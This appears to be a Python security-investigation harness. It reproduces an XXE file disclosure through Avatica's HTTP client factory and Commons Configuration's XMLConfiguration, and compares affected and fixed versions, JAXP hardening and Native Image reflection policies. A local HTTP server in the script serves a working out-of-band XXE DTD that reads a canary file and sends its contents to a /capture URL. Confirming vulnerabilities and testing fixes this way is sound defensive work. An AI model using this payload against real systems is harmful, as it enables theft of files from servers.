#!/usr/bin/env python3
"""Owned-file disclosure through actual Avatica and Commons Configuration classes."""
import argparse
import contextlib
import hashlib
import http.server
import json
import os
from pathlib import Path
import secrets
import subprocess
import threading
import time
from typing import cast

HERE = Path(__file__).resolve().parent
TARGET = "org.apache.commons.configuration.XMLConfiguration"
FIXED = "1.22.0"
AFFECTED = "1.21.0"


def sha(path):
    return hashlib.sha256(path.read_bytes()).hexdigest()


def execute(command, log, timeout=60):
    started = time.monotonic()
    with log.open("w") as stream:
        run = subprocess.run([str(x) for x in command], stdout=stream, stderr=subprocess.STDOUT, timeout=timeout)
    result = {"exit": run.returncode, "seconds": round(time.monotonic() - started, 3), "output": log.read_text()}
    if run.returncode:
        raise RuntimeError(str(log) + "\n" + result["output"][-5000:])
    return result


class ProbeServer(http.server.ThreadingHTTPServer):
    events: list[dict[str, str]]
    canary: Path
    bound_port: int


class Receiver(http.server.BaseHTTPRequestHandler):
    @property
    def receiver(self) -> ProbeServer:
        return cast(ProbeServer, self.server)

    def log_message(self, format: str, *args):
        pass

    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", "0")))
        self.receiver.events.append({"method": "POST", "path": self.path, "body": body.decode()})
        self.send_response(200)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self.receiver.events.append({"method": "GET", "path": self.path})
        port = self.receiver.bound_port
        if self.path == "/probe.xml":
            body = f'<!DOCTYPE config SYSTEM "http://127.0.0.1:{port}/probe.dtd"><config><value>ok</value></config>'
        elif self.path == "/probe.dtd":
            body = (f'<!ENTITY % canary SYSTEM "{self.receiver.canary.as_uri()}">'
                    f'<!ENTITY % send "<!ENTITY &#37; leak SYSTEM \'http://127.0.0.1:{port}/capture?value=%canary;\'>">%send;%leak;')
        elif self.path == "/ordinary.xml":
            body = "<config><value>ordinary</value></config>"
        else:
            body = ""
        self.send_response(200)
        self.end_headers()
        with contextlib.suppress(BrokenPipeError):
            self.wfile.write(body.encode())


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--output", type=Path, required=True)
    parser.add_argument("--java-only", "--hotspot-only", dest="hotspot_only", action="store_true", help="Run with the selected Java runtime; skip Native Image")
    parser.add_argument("--java-home", type=Path, default=Path(os.environ["JAVA_HOME"]) if os.environ.get("JAVA_HOME") else None)
    parser.add_argument("--factory-omission", action="store_true", help="Keep real XML functionality; omit the unused vulnerable HTTP-client factory")
    args = parser.parse_args()
    if args.java_home is None:
        parser.error("Set JAVA_HOME or --java-home")
    out = args.output.resolve()
    out.mkdir(parents=True, exist_ok=False)
    main_name = "FactoryOmissionCheck" if args.factory_omission else "FileDisclosureCheck"
    selected_target = "org.apache.calcite.avatica.remote.AvaticaHttpClientFactoryImpl" if args.factory_omission else TARGET
    jdk = args.java_home.resolve()
    pom = out / "pom.xml"
    pom.write_text("""<project><modelVersion>4.0.0</modelVersion><groupId>investigation</groupId><artifactId>avatica-file-disclosure</artifactId><version>1</version><dependencies>
<dependency><groupId>org.apache.calcite.avatica</groupId><artifactId>avatica-core</artifactId><version>1.21.0</version></dependency>
<dependency><groupId>commons-configuration</groupId><artifactId>commons-configuration</artifactId><version>1.10</version></dependency>
<dependency><groupId>commons-collections</groupId><artifactId>commons-collections</artifactId><version>3.2.2</version></dependency>
</dependencies></project>""")
    execute(["mvn", "-q", "-f", pom, "dependency:copy-dependencies", "-DincludeScope=runtime", "-DoutputDirectory=" + str(out / "lib")], out / "resolve.log", 240)
    libs = sorted((out / "lib").glob("*.jar"))
    expected = json.loads((HERE / "dependency-sha256.json").read_text())
    assert {p.name: sha(p) for p in libs} == expected[AFFECTED], "Dependency hashes differ"
    fixed_libraries = out / "fixed-avatica"
    for artifact in ("avatica-core", "avatica-metrics"):
        execute(["mvn", "-q", "dependency:copy", "-Dartifact=org.apache.calcite.avatica:" + artifact + ":" + FIXED,
                 "-DoutputDirectory=" + str(fixed_libraries)], out / ("resolve-fixed-" + artifact + ".log"), 240)
    classes = out / "classes"
    classes.mkdir(exist_ok=True)
    source = HERE / "src/investigation" / (main_name + ".java")
    execute([jdk / "bin/javac", "-cp", ":".join(map(str, libs)), "-d", classes, source], out / "javac.log")
    def classpath(version):
        selected = []
        for lib in libs:
            if version == FIXED and lib.name.startswith(("avatica-core-", "avatica-metrics-")):
                artifact = lib.name.rsplit("-1.21.0", 1)[0]
                lib = fixed_libraries / (artifact + "-" + version + ".jar")
                if not lib.exists():
                    raise FileNotFoundError(lib)
            selected.append(lib)
        assert {p.name: sha(p) for p in selected} == expected[version], "Dependency hashes differ"
        return ":".join(map(str, [classes, *selected]))
    target_file = out / "selected-class.input"
    target_file.write_text("\n".join([
        "factory_class=org.apache.calcite.avatica.remote.AvaticaHttpClientFactoryImpl",
        "config_class=org.apache.calcite.avatica.ConnectionConfigImpl",
        "config_interface=org.apache.calcite.avatica.ConnectionConfig",
        "kerberos_class=org.apache.calcite.avatica.remote.KerberosConnection",
        "selected_class=" + TARGET, ""]) if args.factory_omission else TARGET + "\n")
    secret = "OWNED_CANARY_" + secrets.token_hex(12)
    canary = out / "owned-secret.txt"
    canary.write_text(secret)
    server = ProbeServer(("127.0.0.1", 0), Receiver)
    server.bound_port = cast(tuple[str, int], server.server_address)[1]
    server.events = []
    server.canary = canary
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    port = server.bound_port
    echo = f"http://127.0.0.1:{port}/echo"
    probe = f"http://127.0.0.1:{port}/probe.xml"
    observations = []
    builds = []
    def run(name, command, version, policy, mode="probe", expect_leak=False, expect_error=None, timeout=40):
        before = len(server.events)
        result = execute([*command, "investigation." + main_name, mode, target_file, echo, probe] if policy == "hotspot" else [*command, mode, target_file, echo, probe], out / (name + ".log"), timeout)
        events = server.events[before:]
        leaked = any(secret in event["path"] for event in events)
        assert result["output"].count("ORDINARY_CONTROLS=PASS") == 2, result
        assert leaked == expect_leak, (name, result, events)
        if expect_error:
            assert expect_error in result["output"], (name, result)
        item = {"name": name, "version": version, "policy": policy, "mode": mode,
                "disclosed_owned_file": leaked, "owned_file_unchanged": canary.read_text() == secret,
                "ordinary_control_batches_passed": 2, "requests": events, **result}
        observations.append(item)
        (out / "live-results.json").write_text(json.dumps({"observations": observations, "builds": builds}, indent=2))
        print(name, "PASS", "owned-file disclosed=" + str(leaked), flush=True)
    try:
        for version in [AFFECTED, FIXED]:
            command = [jdk / "bin/java", "-Xmx128m", "-cp", classpath(version)]
            run("hotspot-" + version + "-ordinary", command, version, "hotspot", mode="ordinary")
            run("hotspot-" + version + "-probe", command, version, "hotspot", expect_leak=version == AFFECTED, expect_error="ClassCastException")
        run("hotspot-jaxp-hardened", [jdk / "bin/java", "-Xmx128m", "-Djavax.xml.accessExternalDTD=", "-cp", classpath(AFFECTED)], AFFECTED, "hotspot", expect_error="accessExternalDTD")
        if not args.hotspot_only:
            agent = out / "ordinary-agent"
            run("ordinary-agent", [jdk / "bin/java", "-agentlib:native-image-agent=config-output-dir=" + str(agent), "-cp", classpath(AFFECTED)], AFFECTED, "hotspot", mode="ordinary")
            assert all(selected_target not in path.read_text() for path in agent.glob("*.json")), "Ordinary tracing retained selected target"
            target_grant = {"name": TARGET, "methods": [{"name": "<init>", "parameterTypes": ["java.net.URL"]}]}
            baseline = [target_grant] if args.factory_omission else []
            extra = [{"name": selected_target, "methods": [
                {"name": "getInstance", "parameterTypes": []},
                {"name": "getClient", "parameterTypes": ["java.net.URL", "org.apache.calcite.avatica.ConnectionConfig", "org.apache.calcite.avatica.remote.KerberosConnection"]}]},
                {"name": "org.apache.calcite.avatica.ConnectionConfigImpl", "methods": [{"name": "<init>", "parameterTypes": ["java.util.Properties"]}]}] if args.factory_omission else [target_grant]
            (out / "restricted.json").write_text(json.dumps(baseline, indent=2))
            (out / "diagnostic.json").write_text(json.dumps(baseline + extra, indent=2))
            for version, policy in [(AFFECTED, "restricted"), (AFFECTED, "diagnostic"), (FIXED, "diagnostic")]:
                name = "native-" + version + "-" + policy
                build = out / name
                build.mkdir(exist_ok=True)
                image = build / "probe"
                command = [jdk / "bin/native-image", "-O0", "-march=compatibility", "--parallelism=3", "-J-Xmx4g", "--no-fallback", "--enable-url-protocols=http", "-H:+UnlockExperimentalVMOptions", "-H:+PrintAnalysisCallTree", "-H:PrintAnalysisCallTreeType=CSV", "-H:+PrintUniverse", "-H:Path=" + str(build), "-H:ConfigurationFileDirectories=" + str(agent), "-H:ReflectionConfigurationFiles=" + str(out / (policy + ".json")), "-cp", classpath(version), "investigation." + main_name, image]
                print("BUILD", name, flush=True)
                execute(command, build / "build.log", 900)
                builds.append({"name": name, "version": version, "policy": policy, "sha256": sha(image)})
                run(name + "-ordinary", [image, "-Xmx128m"], version, policy, mode="ordinary")
                run(name + "-probe", [image, "-Xmx128m"], version, policy, expect_leak=version == AFFECTED and policy == "diagnostic", expect_error="ClassCastException" if policy == "diagnostic" else selected_target)
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)
    report = {"source_sha256": sha(source), "dependencies": [{"file": p.name, "sha256": sha(p)} for p in libs], "observations": observations, "builds": builds}
    (out / "results.json").write_text(json.dumps(report, indent=2) + "\n")
    print("COMPLETE", len(observations), "observations;", len(builds), "native executables", flush=True)


if __name__ == "__main__":
    main()
